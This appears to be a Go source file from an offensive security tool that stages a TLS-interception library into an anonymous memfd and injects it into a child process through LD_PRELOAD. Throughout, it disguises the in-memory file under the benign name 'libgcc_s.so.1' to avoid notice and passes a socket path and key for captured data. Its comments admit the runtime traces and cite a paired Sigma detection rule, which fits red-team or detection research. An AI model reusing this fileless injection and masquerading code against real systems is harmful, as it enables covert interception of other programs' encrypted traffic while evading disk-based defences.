//go:build linux && !nocap_tap

package command

import (
	"fmt"
	"os"
)

// stagePreload (Linux) puts the capture library into an anonymous in-memory file
// (memfd) and hands the child an LD_PRELOAD pointing at the inherited fd, so the
// object NEVER touches disk. ExtraFiles pins the memfd at child fd 3 with CLOEXEC
// cleared (dup2), so /proc/self/fd/3 resolves at the child's execve time — the
// same trick pkg/command/reflect_linux.go uses for full-binary reflective exec.
//
// HONESTY: fileless removes the disk artifact, not the runtime footprint. The
// child's environ shows LD_PRELOAD and /proc/<pid>/maps shows the mapped object
// as a "memfd:… (deleted)" region — visible to eBPF/auditd/Falco. Paired
// detection: detection/sigma/tls_preload_intercept_linux.yml.
func stagePreload(lib []byte, sockPath, token string, dbg bool) (env []string, files []*os.File, cleanup func(), err error) {
	// A benign memfd name (shows in /proc/<pid>/maps as "memfd:<name> (deleted)").
	f, err := reflectBacking("memfd", "libgcc_s.so.1", lib)
	if err != nil {
		return nil, nil, nil, fmt.Errorf("intercept: stage library: %w", err)
	}
	env = []string{
		"LD_PRELOAD=/proc/self/fd/3",
		"IPCR_SOCK=unix:" + sockPath,
		"IPCR_KEY=" + token,
	}
	if dbg {
		env = append(env, "IPCR_DBG=1")
	}
	return env, []*os.File{f}, func() { f.Close() }, nil
}
